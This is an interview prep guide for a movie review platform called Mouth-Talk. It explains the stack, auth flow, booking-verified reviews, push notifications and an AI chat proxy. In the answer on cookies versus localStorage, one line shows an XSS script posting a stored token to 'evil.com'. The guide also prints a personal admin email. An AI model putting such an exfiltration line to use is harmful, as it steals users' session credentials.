# 🎬 Mouth-Talk — Interview Prep Guide

## Project in One Line
> A full-stack movie review platform that ensures **review credibility** by verifying moviegoers through their booking IDs before allowing them to submit reviews.

---

## 🛠️ Tech Stack & Why I Chose Each

### Frontend — Vanilla HTML/CSS/JS (ES6+)
| Aspect | Detail |
|---|---|
| **What** | Pure HTML5, CSS3, and modern JavaScript — no React, Angular, or Vue |
| **Why over frameworks?** | Zero build step, no bundle size overhead, faster initial page loads, and complete control over the DOM without virtual DOM abstraction |
| **Pros** | Instant load times, no framework lock-in, easy to deploy as static files, deeper understanding of core web APIs (Fetch, Service Workers, DOM manipulation) |
| **Trade-off acknowledged** | For a larger team or a much bigger app, a component framework would help with reusability — but for this scope, vanilla JS kept things lean and performant |

### Backend — Node.js + Express
| Aspect | Detail |
|---|---|
| **What** | Node.js runtime with Express.js web framework |
| **Why Node.js over Python/Java?** | JavaScript across the entire stack (frontend + backend) eliminates context switching. Express is minimal, un-opinionated, and gives full control over middleware and routing |
| **Why Express over Fastify/Koa?** | Express has the largest ecosystem, most community middleware (cors, cookie-parser, morgan, rate-limiter), and is battle-tested for production |
| **Pros** | Non-blocking I/O is ideal for handling many concurrent API requests (reviews, notifications, chat). Lightweight — the entire server is modular and under ~200 lines |

### Database — MongoDB Atlas (Cloud)
| Aspect | Detail |
|---|---|
| **What** | MongoDB Atlas (managed cloud cluster) using the native `mongodb` driver |
| **Why MongoDB over SQL (PostgreSQL/MySQL)?** | Movie data, reviews, user profiles, and notifications all have flexible, nested schemas that evolve quickly. MongoDB's document model fits this naturally without rigid migrations |
| **Why native driver over Mongoose?** | Mongoose adds an ORM-like abstraction layer that I didn't need. The native driver gives direct control over queries, indexes, and aggregations without the overhead |
| **Pros** | Schema flexibility, horizontal scalability, built-in Atlas features (monitoring, backups), and a natural JSON-in/JSON-out workflow with the Express API |

### Resilience — Hybrid Data Strategy (MongoDB + Local JSON Fallback)
| Aspect | Detail |
|---|---|
| **What** | Every data operation checks `if (collection)` → use MongoDB, `else` → read/write from local `.json` files |
| **Why?** | If MongoDB Atlas is unreachable (network issues, free-tier limits), the app still works with local JSON — zero downtime for the user |
| **On startup** | Server syncs MongoDB data → local JSON as a backup snapshot |
| **Pros** | Graceful degradation, great for development (no DB setup needed), and acts as an automatic backup layer |

### Authentication — Firebase Auth + Custom JWT
| Aspect | Detail |
|---|---|
| **What** | Firebase handles **identity verification** (Google & Phone login). Backend issues its own **JWT** stored in an HTTP-only cookie |
| **Why Firebase over building auth from scratch?** | Firebase handles OAuth complexities, phone OTP infrastructure, and token verification — building this from scratch would take weeks and be less secure |
| **Why custom JWT on top of Firebase?** | Firebase tokens are short-lived and meant for Firebase services. A custom JWT gives me control over session duration (7 days), payload content, and cookie-based storage |
| **Why HTTP-only cookie over localStorage?** | HTTP-only cookies **cannot be accessed by JavaScript**, making them immune to XSS (Cross-Site Scripting) attacks — the #1 web vulnerability. localStorage tokens can be stolen by any injected script |

### AI Chat — OpenRouter API
| Aspect | Detail |
|---|---|
| **What** | Backend proxy route (`/api/chat`) that forwards user messages to OpenRouter's API (using Nvidia Nemotron model) |
| **Why OpenRouter over directly calling OpenAI?** | OpenRouter is a unified gateway to 100+ models. I can switch between GPT, Claude, Llama, Nemotron etc. by just changing one env variable — no code changes needed |
| **Why proxy through backend?** | API keys stay on the server — never exposed to the frontend. Also enables rate limiting and input validation before forwarding to the AI |

### Push Notifications — Web Push (VAPID) + Service Worker
| Aspect | Detail |
|---|---|
| **What** | `web-push` library with VAPID keys for server-side push; Service Worker on the client to receive and display notifications |
| **Why Web Push over WebSockets?** | Web Push works even when the user has **closed the browser tab**. WebSockets require the tab to be open. For notifications like "someone liked your review," push is the right tool |
| **Pros** | No third-party service required (unlike FCM), works across browsers, and the Service Worker also enables PWA caching for offline support |

### Input Validation — express-validator
| Aspect | Detail |
|---|---|
| **What** | Declarative validation middleware using `express-validator` on all POST/PATCH routes |
| **Why?** | Prevents injection attacks, ensures data integrity (e.g., rating must be 1-5, booking ID must be alphanumeric), and returns clean error messages to the frontend |

### Monitoring — prom-client (Prometheus Metrics)
| Aspect | Detail |
|---|---|
| **What** | Exposes a `/metrics` endpoint with default Node.js metrics (event loop lag, memory, GC) |
| **Why?** | Production-ready observability. Can be scraped by Prometheus/Grafana for dashboards and alerting without adding heavy APM tools |

---

## 🔄 Application Workflow

### 1. User Opens the App
```
Browser → GET / → Express serves static frontend (index.html)
                 → Service Worker registers → caches CSS/JS/images for fast reloads
```

### 2. Authentication Flow
```
┌──────────────────────────────────────────────────────────────┐
│  User clicks "Login with Google" or "Login with Phone"       │
│         ↓                                                    │
│  Firebase SDK handles OAuth/OTP on the client side           │
│         ↓                                                    │
│  Firebase returns an idToken                                 │
│         ↓                                                    │
│  Frontend sends idToken → POST /api/auth/google (or /phone)  │
│         ↓                                                    │
│  Backend verifies idToken using firebase-admin SDK           │
│         ↓                                                    │
│  Backend creates/updates user in MongoDB                     │
│         ↓                                                    │
│  Backend generates a custom JWT (7-day expiry)               │
│         ↓                                                    │
│  JWT is set as an HTTP-only Secure Cookie                    │
│         ↓                                                    │
│  All subsequent API calls automatically include the cookie   │
└──────────────────────────────────────────────────────────────┘
```

### 3. Route Protection (auth-guard.js)
```
User navigates to a protected page (e.g., profile, review submission)
         ↓
auth-guard.js runs → calls GET /api/auth/me
         ↓
Backend verifies JWT cookie → returns user data OR 401
         ↓
If 401 → redirect to login page
If OK  → page loads with user context
```

### 4. Core Feature — Verified Review Submission
```
┌────────────────────────────────────────────────────────────────┐
│  THE KEY DIFFERENTIATOR                                        │
│                                                                │
│  User wants to review a movie                                  │
│         ↓                                                      │
│  Must enter their Booking ID (from their ticket)               │
│         ↓                                                      │
│  Frontend → POST /api/verify-booking { bookingId, movieId }    │
│         ↓                                                      │
│  Backend checks bookings collection:                           │
│    ✗ Invalid ID → 404 "Invalid booking ID"                     │
│    ✗ Already used → 400 "Booking ID already used for a review" │
│    ✓ Valid & unused → allow review submission                   │
│         ↓                                                      │
│  Review is saved + booking ID is marked as "used"              │
│         ↓                                                      │
│  ONE booking ID = ONE review (prevents spam & fake reviews)    │
└────────────────────────────────────────────────────────────────┘
```

### 5. Social Features — Reactions, Comments, Follow
```
Like/Dislike a review → POST /api/reviews/:id/react
    → Toggle logic (like → unlike → dislike) with atomic MongoDB $inc
    → Triggers a notification to the review author

Comment on a review → POST /api/reviews/:id/comments
    → Supports nested replies (parentId field)
    → Triggers notification to review author / parent commenter

Follow a user → POST /api/follow { followingId }
    → Creates a follow relationship
    → Triggers notification to the followed user
```

### 6. AI Chatbot Flow
```
User sends a message in the chat widget
         ↓
Frontend → POST /api/chat { messages: [...conversationHistory] }
         ↓
Backend validates input + checks API key
         ↓
Backend forwards to OpenRouter API (with model from .env)
         ↓
OpenRouter returns AI response
         ↓
Backend extracts reply → sends to frontend
         ↓
Chat widget renders the AI response with markdown support
```

### 7. Notification & Push Flow
```
An event occurs (like, comment, follow)
         ↓
notification.js service creates in-app notification in DB
         ↓
Looks up recipient's push subscriptions
         ↓
Sends Web Push via VAPID to all registered devices
         ↓
Service Worker receives push event → shows native OS notification
         ↓
User clicks notification → opens the relevant page
```

### 8. Admin Workflow
```
Admin (verified by email whitelist in .env) can:
  → Add new movies with poster images (POST /api/movies)
  → Upload images (POST /api/upload-image → processed via Sharp)
  → Manage movie categories (Tollywood, Bollywood, etc.)
  → Data syncs to MongoDB + local JSON backup on startup
```

---

## 🏗️ Project Architecture Overview

```
mouth-talk/
├── frontend/                     # Static frontend (served by Express)
│   ├── index.html                # Landing page
│   ├── sw.js                     # Service Worker (caching + push)
│   ├── manifest.json             # PWA manifest
│   ├── pages/                    # 16+ HTML pages
│   │   ├── login.html            # Firebase Auth UI
│   │   ├── onboarding.html       # New user onboarding quiz
│   │   ├── review.html           # Booking-verified review form
│   │   ├── movie.html            # Individual movie page
│   │   ├── profile.html          # User profile + settings
│   │   ├── tolly.html            # Telugu movies catalog
│   │   ├── kollywood.html        # Tamil movies catalog
│   │   └── ... (Hindi, Kannada, Malayalam, Hollywood, Web Series)
│   └── assets/
│       ├── css/                  # Modular stylesheets
│       └── js/                   # Modular scripts (auth-guard, notifications, etc.)
│
├── backend/
│   ├── server.js                 # Express app + startup + static serving
│   ├── config/
│   │   ├── db.js                 # MongoDB connection + collection registry + indexes
│   │   ├── cors.js               # Dynamic CORS whitelist
│   │   └── firebase-admin.js     # Firebase Admin SDK init
│   ├── middleware/
│   │   ├── auth.js               # JWT verification middleware
│   │   ├── admin.js              # Admin-only route guard
│   │   └── validate.js           # express-validator rule sets
│   ├── routes/
│   │   ├── auth.js               # Google/Phone login, profile, onboarding
│   │   ├── movies.js             # CRUD + image upload + category browsing
│   │   ├── reviews.js            # Submit (with booking verification) + reactions
│   │   ├── comments.js           # Nested comments + reactions
│   │   ├── follow.js             # Follow/unfollow + follower lists
│   │   ├── notifications.js      # In-app notifications + push subscriptions
│   │   ├── bookings.js           # Booking ID verification
│   │   ├── users.js              # User search + public profiles
│   │   ├── theatres.js           # Theatre listings
│   │   └── chat.js               # AI chat proxy to OpenRouter
│   ├── services/
│   │   └── notification.js       # Create notification + send Web Push
│   └── utils/
│       ├── json-store.js         # Local JSON read/write (fallback layer)
│       └── helpers.js            # ID generation, ObjectId conversion
│
└── package.json                  # Dependencies & scripts
```

---

## 🎯 Potential Interview Questions & Answers

---

### 🖥️ Frontend (Vanilla JS) Questions

#### Q: "Why not use React or Next.js?"
> For a content-focused platform with 16 distinct pages, vanilla JS avoids the ~40-80KB framework overhead. Each page loads only the JS it needs. No build pipeline means faster development iteration and simpler deployment. If the project scaled to a team of 5+ developers, I'd consider migrating to React for component reusability.

#### Q: "How do you manage state without a framework like React?"
> Each page is self-contained — it fetches its own data on load via the Fetch API and renders it directly into the DOM. Shared state like the logged-in user is retrieved from the `/api/auth/me` endpoint and stored in a local variable within the page script. There's no global state store because each page is a separate HTML file with its own scoped JS, so there's no risk of state leaking between views.

#### Q: "How do you handle routing without a SPA framework?"
> It's a multi-page application (MPA). Each page is a separate `.html` file (e.g., `login.html`, `review.html`, `profile.html`). Navigation is standard `<a href>` links. On the backend, Express serves these as static files, and there's a wildcard fallback (`app.get('*')`) that serves `index.html` for any unmatched non-API route — giving SPA-like behavior where needed.

#### Q: "Without a component system, how do you avoid code duplication?"
> Common logic like authentication checking (`auth-guard.js`), notification handling (`notifications.js`), and navigation search (`nav-search.js`) are extracted into modular JS files under `assets/js/`. Each page imports only the modules it needs via `<script>` tags. CSS is similarly modular — `performance.css`, `responsive.css`, `notifications.css`, etc.

#### Q: "What caching strategy does your Service Worker use and why?"
> I use two strategies: (1) **Cache-first** for fonts and images — these rarely change, so serving from cache avoids network requests entirely. (2) **Stale-while-revalidate** for CSS and JS — the cached version loads instantly while a fresh copy is fetched in the background for the next visit. I intentionally **don't cache** HTML pages (to avoid stale auth states) or API calls (to always show fresh data).

#### Q: "What makes your app a PWA?"
> Three things: a `manifest.json` (app name, icons, theme color), a Service Worker (caching + push notifications), and the app is served over HTTPS. Users can "install" it to their home screen and it works offline for cached assets. Push notifications arrive even when the browser tab is closed.

---

### ⚙️ Backend (Node.js + Express) Questions

#### Q: "Why Express over Fastify or NestJS?"
> Express has the largest middleware ecosystem — `cors`, `cookie-parser`, `morgan`, `express-rate-limit`, `express-validator` all plug in with one line. Fastify is faster but its plugin ecosystem is smaller. NestJS adds an opinionated TypeScript-first architecture with decorators and dependency injection, which is overkill for this project's scope. Express gave me exactly the control I needed without the overhead.

#### Q: "How did you structure your backend?"
> I followed a clean separation: `config/` for database and CORS setup, `middleware/` for auth and validation, `routes/` for each feature (10 route files), `services/` for business logic like notifications, and `utils/` for shared helpers. The main `server.js` is just the glue — it mounts middleware and routes, nothing more. Each route file is an Express Router that's independently testable.

#### Q: "How do you handle errors in your API?"
> Express has a central error handler at the bottom of the middleware stack. It catches any unhandled errors and returns a JSON response with the error message — never HTML. Individual routes use try-catch blocks and return appropriate HTTP status codes (400 for bad input, 401 for auth failures, 404 for not found, 500 for server errors). This ensures the frontend always gets predictable JSON responses.

#### Q: "How do you handle input validation?"
> I use `express-validator` with declarative rule sets defined in `middleware/validate.js`. Each route has its own validation chain — for example, `reviewRules` checks that `bookingId` is alphanumeric, `rating` is between 1-5, and `text` is under 5000 characters. The `handleValidation` middleware collects all errors and returns a 400 with field-level error details. This prevents injection attacks and ensures data integrity at the API boundary.

#### Q: "What is morgan and prom-client doing in your server?"
> `morgan('short')` logs every HTTP request (method, URL, status code, response time) to the console — essential for debugging in production. `prom-client` exposes a `/metrics` endpoint with Node.js runtime metrics (event loop lag, heap memory, GC pauses) in Prometheus format. This can be scraped by monitoring tools like Grafana for production dashboards and alerting without adding heavy APM libraries.

#### Q: "How does your CORS configuration work?"
> I built a dynamic CORS whitelist in `config/cors.js`. It allows `localhost` origins for development and production domains (like `mouth-talk.onrender.com`). Additional origins can be added via the `ALLOWED_ORIGINS` env variable. Non-whitelisted origins are actively rejected (not just logged) with a console warning. `credentials: true` is enabled so HTTP-only cookies are included in cross-origin requests.

---

### 🗃️ MongoDB Questions

#### Q: "Why MongoDB over PostgreSQL?"
> Movie data, reviews, user profiles, and notifications all have flexible schemas. A movie might have optional fields like `trailer`, `cast[]`, or `soundtrack`. In PostgreSQL, every schema change needs an `ALTER TABLE` migration. In MongoDB, I can add fields on the fly without downtime. The document model also maps directly to JSON — what the API receives is what the DB stores. No ORM translation needed.

#### Q: "Why the native MongoDB driver instead of Mongoose?"
> Mongoose adds a schema definition layer and virtual population system on top of MongoDB. For my use case, I wanted raw control — direct `find()`, `updateOne()`, and `$inc` operations without Mongoose's middleware hooks and validation intercepting my queries. The native driver is also lighter (fewer dependencies) and maps 1:1 to MongoDB's query language, so everything I learn transfers directly to MongoDB Compass or the shell.

#### Q: "How do you handle database indexes?"
> On startup, `db.js` programmatically creates indexes for all collections. For example: `{ uid: 1 }` unique index on users, `{ movieId: 1, bookingId: 1 }` compound unique index on bookings (so each booking ID is unique per movie), `{ likes: -1, createdAt: -1 }` compound index on reviews for sorting. Indexes ensure queries stay fast as data grows — without them, MongoDB would do full collection scans.

#### Q: "What is your hybrid fallback strategy and why?"
> Every data operation has two code paths: `if (collection)` uses MongoDB, `else` reads/writes from local `.json` files in `backend/data/`. On startup, if MongoDB is connected, the server syncs all movie data from MongoDB into `movies.json` as a backup snapshot. If MongoDB goes down later (network issue, Atlas maintenance), the app seamlessly falls back to local JSON. Users never see an error — they just get slightly stale data.

#### Q: "What happens with concurrent writes to JSON files?"
> This is a known limitation of the JSON fallback. Node.js is single-threaded, so `readJSON → modify → writeJSON` is safe for low traffic. But under heavy concurrent writes, you could get a race condition where two requests read the same file, both modify it, and the last write wins. In practice, this only affects the fallback path — the primary path uses MongoDB which handles concurrency natively with atomic operations like `$inc` and `$set`.

---

### 🔐 Authentication & Security Questions

#### Q: "Walk me through the full authentication flow."
> User clicks "Login with Google" → Firebase SDK opens Google OAuth popup → Google returns an `idToken` → frontend sends it to `POST /api/auth/google` → backend verifies it using `firebase-admin.auth().verifyIdToken()` → extracts `uid`, `email`, `name` → upserts the user in MongoDB → generates a custom JWT with 7-day expiry → sets it as an HTTP-only secure cookie → all subsequent requests automatically include this cookie. No token is ever stored in localStorage or JavaScript-accessible memory.

#### Q: "Why use Firebase for auth AND a custom JWT? Why not just Firebase tokens?"
> Firebase tokens are short-lived (1 hour) and designed for Firebase services (Firestore, Storage). I needed a session token I fully control — 7-day expiry, custom payload (uid, email, name), and cookie-based storage. Firebase handles the hard part (OAuth, phone OTP verification, identity provider integration). My custom JWT handles the easy part (session management) in a way that's secure and independent of Firebase's infrastructure.

#### Q: "Why HTTP-only cookies over localStorage for JWT?"
> HTTP-only cookies cannot be read by JavaScript — `document.cookie` won't see them, `localStorage.getItem()` can't access them. This makes them immune to XSS (Cross-Site Scripting), the #1 web vulnerability. If an attacker injects a script via a comment or review, they cannot steal session tokens. With localStorage, any injected script can trivially do `fetch('evil.com', { body: localStorage.getItem('token') })`.

#### Q: "How do you protect against CSRF with cookies?"
> The cookie is set with `sameSite: 'lax'` in development (blocks cross-site POST requests) and `sameSite: 'none'` + `secure: true` in production (required for cross-origin deployment). Additionally, all state-changing routes require the JWT to be valid — so even if a CSRF request is made, it would need a valid cookie that the browser only sends to my specific origin.

#### Q: "How does admin access work?"
> Admin emails are defined in the `.env` file (`ADMIN_EMAILS=ramaiah5496@gmail.com`). When `/api/auth/me` is called, the backend checks if the user's email is in this list and returns `isAdmin: true`. Admin-only routes (like adding movies) use an `admin.js` middleware that verifies both the JWT and the admin email. There's no admin registration — it's a hardcoded whitelist, which is more secure than a role-based flag that could be tampered with.

#### Q: "What if someone tries to submit a review with a random booking ID?"
> The backend validates the booking ID against the `bookings` collection — checking both that the ID exists for that specific movie AND that it hasn't already been used. If invalid → 404. If already used → 400. The booking ID is also validated by `express-validator` to be alphanumeric only, preventing any SQL/NoSQL injection through that field. One booking ID = one review, no exceptions.

---

### 🤖 AI Chat Questions

#### Q: "How does the AI chat work?"
> The frontend sends the full conversation history to `POST /api/chat`. The backend validates the input, attaches the API key (which the frontend never sees), and forwards the request to OpenRouter's `/v1/chat/completions` endpoint. OpenRouter routes it to the configured model (Nvidia Nemotron by default). The response is extracted and sent back to the frontend. Using OpenRouter means I can swap AI models by changing one env variable — no code changes.

#### Q: "Why OpenRouter instead of directly calling OpenAI or Anthropic?"
> OpenRouter is a unified API gateway to 100+ models (GPT-4, Claude, Llama, Nemotron, etc.). If OpenAI has an outage, I switch to Claude in 10 seconds by changing `OPENROUTER_MODEL` in `.env`. If pricing changes, I switch to a cheaper model. Direct integrations lock you to one provider and require code changes for each new model. OpenRouter gives me vendor flexibility with zero code changes.

#### Q: "Why proxy the AI call through your backend instead of calling from the frontend?"
> Three reasons: (1) **Security** — the API key never reaches the browser. If it were in frontend code, anyone could extract it from DevTools and drain my credits. (2) **Rate limiting** — I can apply `express-rate-limit` on the `/api/chat` route to prevent abuse. (3) **Validation** — the backend validates that the message isn't empty and the API key is configured before making the external call.

#### Q: "How do you handle API errors from OpenRouter?"
> The backend checks `openRouterRes.ok` and returns user-friendly error messages based on the status code: 401 → "Check your API key", 402 → "Insufficient credits", 429 → "Rate limit exceeded". For unexpected errors, it returns a generic "AI service error" with the status code for debugging. The frontend displays these messages in the chat UI so the user knows what went wrong.

---

### 🔔 Notification & Push Questions

#### Q: "How do push notifications work in your app?"
> When an event occurs (like, comment, follow), the `notification.js` service: (1) Creates an in-app notification document in MongoDB. (2) Looks up all push subscriptions for the recipient. (3) Sends a Web Push via the `web-push` library using VAPID keys. The client's Service Worker receives the push event and shows a native OS notification with title, body, and icon — even if the browser tab is closed.

#### Q: "What are VAPID keys?"
> VAPID (Voluntary Application Server Identification) keys are a public/private key pair that identify your server to push services (like Google's FCM or Mozilla's push service). The public key is shared with the browser when subscribing; the private key signs the push messages on the server. This proves the push came from your server, not an impersonator. I generate them with `npx web-push generate-vapid-keys`.

#### Q: "What happens when a push subscription expires?"
> When `webpush.sendNotification()` returns a 404 or 410 status, the subscription is invalid (user unsubscribed, browser changed, or the subscription expired). The backend automatically deletes that subscription from the database to keep it clean. This is handled in the `sendPushNotification()` function — it's a self-cleaning system.

#### Q: "Why Web Push over Firebase Cloud Messaging (FCM)?"
> Web Push with VAPID is a W3C standard — it works across Chrome, Firefox, Edge, and Safari without depending on Google's infrastructure. FCM is Google-specific and requires a Firebase project config on the client. Since I already use Firebase only for auth, I didn't want to couple notifications to Firebase too. VAPID gives me full control with no third-party dashboard or quota limits.

---

### 🏗️ Architecture & Design Decision Questions

#### Q: "How do you prevent fake reviews?"
> Every review requires a valid booking ID verified against the database. Each booking ID can only be used once — after a review is submitted, the booking is marked as `used: true` with a timestamp. This ensures: (1) Only actual moviegoers can review. (2) One person can't flood reviews using the same ticket. (3) The booking ID is validated as alphanumeric to prevent injection.

#### Q: "What happens if MongoDB goes down?"
> The app gracefully degrades to local JSON files. Every data operation has a fallback: `if (collection)` → MongoDB, `else` → JSON. On startup, the server syncs MongoDB data to local JSON as a backup. Users experience zero downtime. When MongoDB comes back, new data written to JSON can be synced back.

#### Q: "How would you scale this application?"
> **Backend**: Node.js is already non-blocking, so it handles concurrent I/O well. For more throughput, I'd run multiple instances behind a load balancer (PM2 cluster mode or Kubernetes). **Database**: MongoDB Atlas supports auto-scaling and sharding. I'd shard by `movieId` for reviews since that's the most common query pattern. **Frontend**: It's static files — I'd put them behind a CDN (Cloudflare, CloudFront) for global edge caching. **Push**: Web Push is fire-and-forget, so it already scales naturally.

#### Q: "How do you handle the like/dislike toggle logic?"
> It's a three-state toggle implemented with atomic MongoDB operations. When a user reacts: (1) No existing reaction → insert reaction + `$inc` the like/dislike count. (2) Same reaction again → delete reaction + `$inc` by -1 (un-react). (3) Different reaction → update reaction type + `$inc` new type by +1 and old type by -1. All done atomically to prevent race conditions with concurrent likes.

#### Q: "What's the Service Worker doing?"
> Two jobs: (1) **Caching** — static assets (CSS, JS, images, fonts) are cached using stale-while-revalidate for instant second loads. API requests and HTML pages are intentionally NOT cached to prevent stale data or auth redirect loops. (2) **Push** — listens for push events from the server and shows native OS notifications even when the tab is closed. On click, it opens the relevant page.

#### Q: "How do you handle image uploads?"
> The frontend converts the image to a base64 string and sends it to `POST /api/upload-image`. The backend uses the `sharp` library to process the image (resize, compress, convert format) before saving it. The `express-validator` validates the filename and ensures the base64 data is present. Admin-only access is enforced so random users can't upload images.

#### Q: "If you were to start over, what would you do differently?"
> I'd consider TypeScript for the backend to catch type errors at build time — especially for complex MongoDB query results. I'd also add automated tests (Jest for unit tests, Supertest for API integration tests) from day one. For the frontend, if the feature set grew significantly, I'd migrate to a component framework like React or Svelte for better code reuse across the 16+ pages.

